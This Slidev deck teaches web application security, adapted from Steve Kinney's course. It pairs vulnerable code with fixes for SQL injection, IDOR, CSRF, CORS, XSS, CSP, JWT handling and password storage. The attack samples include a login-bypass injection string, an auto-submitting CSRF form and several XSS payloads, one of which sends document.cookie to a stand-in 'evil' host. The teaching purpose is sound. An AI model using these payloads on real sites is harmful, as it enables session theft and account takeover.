---
theme: seriph
title: Web Security
info: |
  A pragmatic, exploit-driven walk through web application security.
  Adapted from Steve Kinney's *Web Security* — see /web-security/ guide.
class: text-center
highlighter: shiki
lineNumbers: true
drawings:
  persist: false
transition: slide-left
mdc: true
fonts:
  sans: Inter
  mono: JetBrains Mono
colorSchema: dark
---

# Web Security

Trust boundaries · Attacks · Defenses

<!--
Every chapter shows the vulnerable code first, then the structural fix.
-->

---
layout: default
---

# What we'll cover

<div class="pt-6 max-w-2xl mx-auto text-lg leading-loose">

- Defense in depth · CIA · cookies & sessions
- Identity vs. authorization
- Session hijacking · SQL injection · IDOR
- CSRF · CORS · XSS
- Content Security Policy
- Clickjacking · `postMessage` · JWT pitfalls
- Password hashing · secret rotation · production checklist

</div>

---
layout: default
---

# Defense in depth

<div grid="~ cols-[1.1fr_1fr] gap-8" class="pt-2 items-center">

<div>

<svg viewBox="0 0 640 260" xmlns="http://www.w3.org/2000/svg" class="w-full">
  <style>
    .layer { stroke: currentColor; stroke-width: 1.5; }
    .lbl   { fill: currentColor; font-family: sans-serif; font-size: 13px; font-weight: 600; }
    .ttl   { fill: currentColor; font-family: sans-serif; font-size: 14px; font-weight: 700; }
  </style>

  <rect x="40"  y="20"  width="560" height="36" rx="4" class="layer" fill="#868e9620"/>
  <text x="320" y="43" text-anchor="middle" class="lbl">Layer 1 — Network</text>

  <rect x="80"  y="66"  width="480" height="36" rx="4" class="layer" fill="#3498db20"/>
  <text x="320" y="89" text-anchor="middle" class="lbl">Layer 2 — Browser policies</text>

  <rect x="120" y="112" width="400" height="36" rx="4" class="layer" fill="#2ecc7120"/>
  <text x="320" y="135" text-anchor="middle" class="lbl">Layer 3 — App logic</text>

  <rect x="160" y="158" width="320" height="36" rx="4" class="layer" fill="#f39c1220"/>
  <text x="320" y="181" text-anchor="middle" class="lbl">Layer 4 — Storage</text>

  <rect x="220" y="204" width="200" height="36" rx="4" class="layer" fill="#e74c3c30"/>
  <text x="320" y="227" text-anchor="middle" class="ttl">DATA</text>
</svg>

</div>

<div>

<v-clicks>

- **Network** — TLS · HSTS · WAF · rate limiting
- **Browser policies** — CSP · SameSite · HttpOnly · CORS
- **App logic** — authn · authz · CSRF tokens · validation
- **Storage** — hashing · encryption · KMS

</v-clicks>

<div v-click class="pt-6 italic opacity-80">

> Many imperfect walls beat one perfect wall.

</div>

</div>

</div>

---

# The CIA Triad — what you're protecting

<div class="pt-6 max-w-3xl">

<v-clicks>

- **Confidentiality** — only authorized parties can read.
  *Encryption, access control, careful logging.*

- **Integrity** — only authorized parties can write.
  *Signed cookies, parameterized queries, output escaping.*

- <span class="opacity-50">**Availability** — the system stays up under load and attack.
  *Rate limiting, timeouts, graceful degradation.* — **out of scope here; server-side concern.**</span>

</v-clicks>

<div v-click class="pt-10 text-sm opacity-80">

We focus on **C & I**. Every defense in this deck maps to one or both.
Availability lives with the infra / ops side — DDoS protection, autoscaling, SLOs.

</div>

</div>

---

# Cookies & sessions — carrying identity

HTTP is stateless. Every request stands alone — but you need to know **who** is asking.
The fix: a small piece of state, sent with every request. **A cookie.**

````md magic-move {lines: true}
```js
// ❌ Identity in the cookie value
res.cookie('user', JSON.stringify({
  id: userId,
  role: 'admin',
}));
// User opens DevTools → edits role → reload.
// Welcome, "admin".
```

```js
// ✅ Opaque random session ID; identity lives server-side
const crypto = require('node:crypto');
const sessions = new Map(); // → Redis / DB in production

app.post('/login', async (req, res) => {
  const user = await verifyPassword(req.body.email, req.body.password);
  const sid = crypto.randomBytes(32).toString('base64url');
  sessions.set(sid, { userId: user.id, createdAt: Date.now() });

  res.cookie('sid', sid, {
    httpOnly: true,                                  // 1
    secure:   process.env.NODE_ENV === 'production', // 2
    sameSite: 'lax',                                 // 3
    maxAge:   1000 * 60 * 60 * 8,                    // 4
  });
  res.redirect('/dashboard');
});
```
````

---

# Identity ≠ authorization

Cookies tell you **who is asking**. They don't tell you **what they're allowed to do**.

````md magic-move {lines: true}
```js
// ❌ "If you don't see the link, you can't visit /admin"
app.get('/', (req, res) => {
  if (!req.cookies.admin) {
    return res.send('<a href="/login">Login</a>');
  }
  return res.send('<a href="/admin">Admin panel</a>');
});

app.get('/admin', (req, res) => {
  res.send(adminContent); // 🚨 anyone who guesses the URL gets in
});
```

```js
// ✅ Enforce on the server, per request
app.get('/admin', requireRole('admin'), (req, res) => {
  res.send(adminContent);
});

function requireRole(role) {
  return (req, res, next) => {
    if (req.user?.role !== role) return res.sendStatus(403);
    next();
  };
}
```
````

<div v-click class="pt-4 text-sm opacity-80">

Client validation is **UX**. Server validation is **security**. — *Now: what happens when this gets violated.*

</div>

---

# SQL injection

```js {1-7|3-5|6|7|all}
const email    = req.body.email;
const password = req.body.password;

// ❌ String concatenation = data becomes grammar
const sql = `SELECT * FROM users
             WHERE email = '${email}'
             AND   password = '${password}'`;
const rows = await db.query(sql);
```

<div v-click class="pt-4">

Attacker sends `email = admin' --`:

```sql
SELECT * FROM users
WHERE email = 'admin' --' AND password = '…'
```

The rest is commented out. Login as admin, no password.

</div>

---

# Parameterized queries: rebuild the boundary

````md magic-move {lines: true}
```js
// ❌
const sql = `SELECT * FROM users
             WHERE email = '${email}' AND password = '${password}'`;
const rows = await db.query(sql);
```

```js
// ✅ Statement structure is fixed before user data is bound
const stmt = db.prepare(
  'SELECT * FROM users WHERE email = ? AND password_hash = ?'
);
const user = stmt.get(email, hashedPassword);
// User input is delivered to the engine as a typed value.
// It cannot be re-parsed as SQL.
```
````

<div v-click class="pt-6 text-sm opacity-80">

Same pattern for **NoSQL** (operator allow-list), **shell** (`execFile` with argv array), **HTML** (templating with auto-escape).

</div>

---

# IDOR — privilege escalation by URL

```js
// ❌ Auth checks "user is logged in" but not "owns this order"
app.get('/api/orders/:id', requireAuth, async (req, res) => {
  const order = await db.orders.findById(req.params.id);
  res.json(order); // 🚨 user 7 reads order 48 belonging to user 12
});
```

<v-click>

```js
// ✅ Authorize per resource: who AND what
app.get('/api/orders/:id', requireAuth, async (req, res) => {
  const order = await db.orders.findById(req.params.id);
  if (!order || order.user_id !== req.user.id) {
    return res.sendStatus(404); // 404, not 403 — don't leak existence
  }
  res.json(order);
});
```

</v-click>

---

# CSRF — the browser as confused deputy

The attacker **cannot read** your session cookie.
They don't need to. The browser **sends it for them**.

```html
<!-- evil.example -->
<form id="f" action="https://bank.example/transfer" method="POST">
  <input type="hidden" name="to"     value="attacker">
  <input type="hidden" name="amount" value="9999">
</form>
<script>document.getElementById('f').submit();</script>
```

<div v-click class="pt-4 opacity-80">

Victim is logged into `bank.example` in another tab.
They visit `evil.example`. Their browser POSTs to `bank.example` with cookies attached.

</div>

---

# CSRF — synchronizer token

```js {all|3-7|9-19|11|13-14|15-18}
const crypto = require('node:crypto');

app.use((req, res, next) => {
  if (!req.session.csrf) {
    req.session.csrf = crypto.randomBytes(32).toString('base64url');
  }
  res.locals.csrf = req.session.csrf;        // → render into <form>
  next();
});

app.post('/transfer', (req, res, next) => {
  const sent  = req.body._csrf;
  const known = req.session.csrf;
  if (!sent || !known) return res.sendStatus(403);
  // Constant-time comparison to defeat timing attacks
  const a = Buffer.from(sent), b = Buffer.from(known);
  if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) {
    return res.sendStatus(403);
  }
  next();
});
```

---

# CSRF — the layered defense

<div grid="~ cols-2 gap-6">

<div>

### Always

- `SameSite=Lax` on session cookies
- Synchronizer (or double-submit) token on every state-changing form
- Validate `Origin` / `Referer` headers
- **Never mutate state on `GET`**

</div>

<div>

### Sometimes

- `SameSite=Strict` (UX trade-off: links from email drop session)
- Re-auth for sensitive actions (transfer, password change)
- Per-form token rotation

</div>

</div>

<div v-click class="pt-8 text-sm opacity-70">

"It's an API, we don't need CSRF" is only true if the API does **not** accept cookies.
Bearer tokens in headers are immune to classic CSRF.

</div>

---

# `SameSite` — Lax vs Strict

The **cheapest** CSRF defense. Modern browsers default to `Lax`.

<div class="pt-4">

| Value | Top-level GET | Cross-site POST |
|--- | ---|---|
| `Strict` | blocked | blocked |
| `Lax` | **allowed** | blocked |
| `None` | allowed | allowed (requires `Secure`) |

</div>

<v-clicks>

- `Lax` blocks the form-POST CSRF we just built — the attacker's POST is cross-site, cookie is stripped, the bank never recognizes the user.
- The famous edge case: `Lax` *allows* a **top-level GET**. If `/transfer` accepts `GET`, `Lax` won't save you. **Never mutate on GET.**
- `Strict` is stricter on UX too: a link to your site from email / Slack arrives without the cookie — the user looks logged out. Jarring for share-able SaaS.

</v-clicks>

<div v-click class="pt-4 text-sm opacity-80">

Default to `Lax`. Reach for `Strict` only when the UX cost is acceptable (e.g. banking).

</div>

---

# CORS — opt-in *read* access across origins

The Same-Origin Policy lets you *send* a cross-origin request.
What CORS controls is whether the calling page can **read the response**.

```js
// ❌ Permissive everywhere
app.use(cors({ origin: '*', credentials: true }));
//                    ↑ browser refuses this combo anyway —
//                      but you've signaled intent that's wrong.

// ✅ Echo specific origins from an allow-list
const ALLOWED = new Set(['https://app.example.com', 'https://admin.example.com']);

app.use((req, res, next) => {
  const origin = req.headers.origin;
  if (origin && ALLOWED.has(origin)) {
    res.setHeader('Access-Control-Allow-Origin', origin);
    res.setHeader('Vary', 'Origin');
    res.setHeader('Access-Control-Allow-Credentials', 'true');
  }
  next();
});
```

---

# XSS — attacker code runs as your origin

Three flavors. **Same blast radius.**

<div grid="~ cols-3 gap-4" class="pt-4">

<div class="rounded p-4 bg-gray-800 bg-opacity-50">

### Stored
Payload sits in your DB.
Every viewer's browser runs it.

</div>

<div class="rounded p-4 bg-gray-800 bg-opacity-50">

### Reflected
URL or form input echoed into the response unescaped.

</div>

<div class="rounded p-4 bg-gray-800 bg-opacity-50">

### DOM-based
`location.hash` → `innerHTML`.
The server never sees the payload.

</div>

</div>

<div v-click class="pt-8 text-center text-lg opacity-90">

> *"The blast radius of an unpatched XSS is the same as compromising your server,
> for every user whose browser meets the payload."*

</div>

---

# Stored XSS — the comment field

```js {all|3-5|6-7}
// EJS template:  <li><%- c.body %></li>
//                          ↑ unescaped output
app.post('/comments', async (req, res) => {
  await db.run('INSERT INTO comments (body) VALUES (?)', [req.body.body]);
  res.redirect('/');
});
// Attacker posts:
//   <img src=x onerror="fetch('https://evil/?c='+document.cookie)">
```

<div v-click class="pt-6">

Every subsequent visitor runs the payload **as `yoursite.com`**.
`document.cookie`, `fetch('/api/...')`, anything your JS could do — the attacker can do.

</div>

---

# Reflected XSS — payload in the URL

Mechanically the same as stored — the difference is *where* the payload comes from.
URL parameter instead of DB. The final HTML is identical.

```http
GET /search?q=<script>alert(1)</script>
```

```html
<!-- vulnerable template echoes q -->
<p>Results for: <%- q %></p>
```

<v-click>

Often the payload lands in an **attribute** context, not body. Attackers escape it:

```html
<!-- attacker payload escapes the attribute -->
<input value=""><script>evil()</script>" autofocus>

<!-- variant via inline handler -->
<input value="" autofocus onfocus="evil()">
```

</v-click>

<div v-click class="pt-4 text-sm opacity-80">

CSP with `script-src 'self' 'nonce-…'` refuses both — the injected `<script>` has no nonce, and inline event handlers count as inline scripts without `'unsafe-inline'`.

</div>

---

# DOM-based XSS — the server never sees it

The payload travels through `location.hash`, `postMessage`, `localStorage`.
Sink + source both live in the browser.

```js
// ❌ Case A — sink writes HTML
el.innerHTML = location.hash.slice(1);
// URL: #<img src=x onerror=alert(1)>
```

<v-click>

```js
// ❌ Case B — sink runs string as JS
eval(location.hash.slice(1));
new Function(location.hash.slice(1))();
```

</v-click>

<div v-click class="pt-4">

**What CSP catches:**

- **Case A** — the injected `<img onerror>` fires an inline handler → blocked by `script-src` without `'unsafe-inline'`.
- **Case B** — `eval` / `new Function` → blocked **only if** `'unsafe-eval'` is absent.

</div>

<div v-click class="pt-4 text-sm opacity-80">

If your policy keeps `'unsafe-eval'` for an old bundler, you've removed CSP's only defense against Case B. Fix the sink instead: `textContent`, `JSON.parse`, never `eval`.

</div>

---

# XSS — fix at output, in the right context

````md magic-move {lines: true}
```js
// ❌ Raw HTML insertion
el.innerHTML = userInput;
```

```js
// ✅ For text content
el.textContent = userInput;
```

```js
// ✅ For rich user HTML — DOMPurify with allow-list
import DOMPurify from 'dompurify';

const clean = DOMPurify.sanitize(userHtml, {
  ALLOWED_TAGS: ['p', 'br', 'strong', 'em', 'a', 'ul', 'ol', 'li'],
  ALLOWED_ATTR: ['href', 'title'],
  ALLOWED_URI_REGEXP: /^https?:/i,
});
el.innerHTML = clean;
```
````

<div v-click class="pt-6 text-sm opacity-80">

Or accept **Markdown only** and render through a sanitizing renderer. Less expressive input = smaller attack surface.

</div>

---

# Content Security Policy

CSP is a **backstop**. The XSS payload may reach the browser — but the browser refuses to execute it.

```http
Content-Security-Policy:
  default-src 'self';
  script-src  'self';
  style-src   'self';
  object-src  'none';
  base-uri    'none';
  frame-ancestors 'none';
  report-uri  /csp-report
```

<div v-click class="pt-4 opacity-80">

`default-src 'self'` denies by default. Each directive narrows further.
No `'unsafe-inline'`, no `'unsafe-eval'`. Inline scripts use **nonces** or **hashes**.

</div>

---

# Anatomy of a CSP — the directives

A `;`-separated list. Each directive takes one or more source expressions.

<div class="pt-2 text-sm">

| Directive | Controls | Common values |
|---|---|---|
| `default-src` | Fallback for any unspecified directive | `'self'`, `'none'` |
| `script-src` | `<script>` and inline JS | `'self'`, `'nonce-…'`, `'sha256-…'`, `'strict-dynamic'` |
| `style-src` | `<style>` and inline CSS | `'self'`, `'nonce-…'` |
| `img-src` | `<img>`, favicons | `'self'`, `data:`, `https:` |
| `connect-src` | `fetch`, `XHR`, WebSocket | `'self'`, API origins |
| `font-src` | `@font-face` | `'self'`, `data:`, font CDNs |
| `frame-src` | `<iframe>` sources | specific embed origins |
| `frame-ancestors` | who can embed *you* | `'none'`, `'self'` *(replaces `X-Frame-Options`)* |
| `form-action` | where forms can POST | `'self'` |
| `object-src` | plugins (`<object>`, `<embed>`) | `'none'` *(always)* |
| `base-uri` | what `<base>` can change | `'none'` *(prevents some DOM XSS)* |
| `report-uri` / `report-to` | where violations are reported | `/csp-report` |

</div>

---

# CSP — nonces for trusted inline scripts

```js {all|3-4|5-9|all}
const crypto = require('node:crypto');

app.use((req, res, next) => {
  const nonce = crypto.randomBytes(16).toString('base64');
  res.locals.cspNonce = nonce;
  res.set('Content-Security-Policy',
    `default-src 'self';
     script-src 'self' 'nonce-${nonce}';
     object-src 'none'; base-uri 'none'`);
  next();
});
```

```html
<!-- Your template echoes the nonce. The attacker can't guess it per request. -->
<script nonce="<%= cspNonce %>">
  window.__INITIAL_STATE__ = <%- JSON.stringify(state) %>;
</script>
```

<div v-click class="pt-4 text-sm opacity-80">

Roll out with `Content-Security-Policy-Report-Only` first; collect violations; tighten; flip to enforcing.

</div>

---

# Other attack vectors

<div grid="~ cols-2 gap-6">

<div>

### Clickjacking

Attacker iframes your site, overlays decoy UI, harvests clicks on hidden buttons.

```http
Content-Security-Policy: frame-ancestors 'none'
X-Frame-Options: DENY   ← legacy fallback
```

### Tabnabbing

`target="_blank"` lets the new tab navigate `window.opener`.

```html
<a href="..." target="_blank"
   rel="noopener noreferrer">…</a>
```

</div>

<div>

### postMessage abuse

Cross-window IPC. The receiver is responsible.

```js
const ALLOWED = new Set([
  'https://partner.example.com',
]);

window.addEventListener('message', (e) => {
  if (!ALLOWED.has(e.origin)) return;
  const msg = e.data;
  if (typeof msg !== 'object' || !msg) return;
  if (msg.type === 'set-theme' &&
      ['dark','light'].includes(msg.value)) {
    setTheme(msg.value);
  }
});
```

</div>

</div>

---

# JWT — easy to use, easy to misuse

```js
const { payload } = await jose.jwtVerify(token, secret, {
  algorithms: ['HS256'],   // 1. NEVER trust `alg` from the token header
  issuer:     'my-api',    // 2. iss — who issued it
  audience:   'my-app',    // 3. aud — who it's for
  clockTolerance: '5s',    // 4. bounded skew
});
```

<div v-click class="pt-4">

Common pitfalls:

- `alg: none` accepted because the library obeys the header
- Symmetric secret used to verify an asymmetric `RS256` token (`alg` confusion)
- No `aud` / `iss` validation → token from a different service accepted
- "Logout" doesn't actually invalidate anything — JWTs are stateless

</div>

<div v-click class="pt-4 text-sm opacity-80">

If you need revocation, you need server-side state. Sessions are not obsolete.

</div>

---

# Where to store a JWT

Three options. Three threat profiles.

<div class="pt-2 text-sm">

| Location | XSS reads it? | CSRF risk? | Survives reload? | Notes |
|---|---|---|---|---|
| `localStorage` | **yes** | no (not auto-sent) | yes | Easiest. Worst for XSS. |
| Cookie (`HttpOnly`) | no | **yes** — needs CSRF token | yes | Best blast radius. |
| In-memory variable | no | no | **no** — reload logs you out | Most secure. Worst UX. |

</div>

<div v-click class="pt-6">

### The common compromise

- **Short-lived access token in memory** (≤15 min)
- **Long-lived refresh token** in `HttpOnly`, `SameSite=Strict` cookie — scoped to `/refresh` only
- On reload, the SPA calls `/refresh` and gets a new access token

</div>

---

# JWT — best practices recap

<v-clicks>

- Always specify and verify `alg`, `iss`, `aud`, `exp`.
- Short `exp` for access tokens — **≤15 min**.
- Maintain a denylist (or rotate refresh tokens) for revocation.
- Sign with a strong secret (≥32 random bytes) — or a proper asymmetric keypair.
- **Never** put sensitive data in claims — they're base64, not encrypted.
- Default to the **cookie + memory** pattern unless you have a strong reason not to.

</v-clicks>

---

# Passwords — speed is the enemy

<div grid="~ cols-2 gap-6" class="pt-2">

<div>

❌ `sha256(password)` — millions/sec on commodity GPU.
A leaked DB is a leaked password file.

✅ A **slow** KDF with a **unique salt** per user.

</div>

<div>

```js
const bcrypt = require('bcrypt');
const COST = 12; // ≈100ms/hash — re-evaluate yearly

// Register
const hash = await bcrypt.hash(plain, COST);
await db.users.insert({ email, password_hash: hash });

// Login
const user = await db.users.findByEmail(email);
const ok   = user
  && await bcrypt.compare(plain, user.password_hash);
if (!ok) return res.status(401).send('Invalid credentials');
```

</div>

</div>

<div v-click class="pt-6 opacity-80">

> *"Decades of cryptographic thought have gone into making bcrypt, scrypt, and argon2 slow in the right ways."*

</div>

---

# Secrets — rotation without downtime

```js {all|2|4-6|8-15|all}
// Support multiple secrets: sign with [0], verify with any
const SECRETS = process.env.COOKIE_SECRETS.split(','); // "new,old"

function sign(value) {
  const mac = crypto.createHmac('sha256', SECRETS[0])
    .update(value).digest('base64url');
  return `${value}.${mac}`;
}

function verify(signed) {
  const [value, mac] = signed.split('.');
  return SECRETS.some(secret => {
    const expected = crypto.createHmac('sha256', secret)
      .update(value).digest('base64url');
    return crypto.timingSafeEqual(Buffer.from(mac), Buffer.from(expected));
  }) ? value : null;
}
```

<div v-click class="pt-4 text-sm opacity-80">

Add new secret → deploy → wait for old cookies to expire → remove old secret.
Same pattern works for JWT signing keys.

</div>

---
layout: default
---

# Production hardening checklist

<div grid="~ cols-2 gap-6" class="text-sm pt-2">

<div>

### Auth & sessions
- ☐ Passwords hashed: bcrypt / argon2 @ 100–300 ms
- ☐ Session IDs ≥ 32 random bytes from CSPRNG
- ☐ Cookies: `HttpOnly`, `Secure`, `SameSite=Lax`
- ☐ Explicit `Max-Age`; idle + absolute timeout

### Data flow
- ☐ All SQL parameterized; no string concat
- ☐ Input validated against an explicit schema
- ☐ Output escaped per context; DOMPurify for HTML
- ☐ Authz per resource — who AND what

</div>

<div>

### Headers
- ☐ CSP enforcing, with nonces; no `unsafe-inline`
- ☐ `frame-ancestors 'none'`
- ☐ HSTS with long max-age + preload
- ☐ `X-Content-Type-Options: nosniff`
- ☐ `Referrer-Policy: strict-origin-when-cross-origin`

### Ops
- ☐ All secrets in env / KMS — never in code
- ☐ CORS allow-list; no `*` with credentials
- ☐ CSRF token on every state-changing endpoint
- ☐ Auth events logged; CSP report endpoint live

</div>

</div>


---
layout: center
class: text-center
---

# The thread through every chapter

<div class="text-2xl pt-8 leading-relaxed max-w-3xl mx-auto">

Every vulnerability is **data crossing a trust boundary
without being treated as data**.

</div>

<div v-click class="pt-12 text-lg opacity-80">

Web security is a **practice**, not a project.
Wire it into everyday process — code review, CI, deploy.

</div>

---
layout: end
---

# Thanks

Questions, exploits, and PRs welcome.
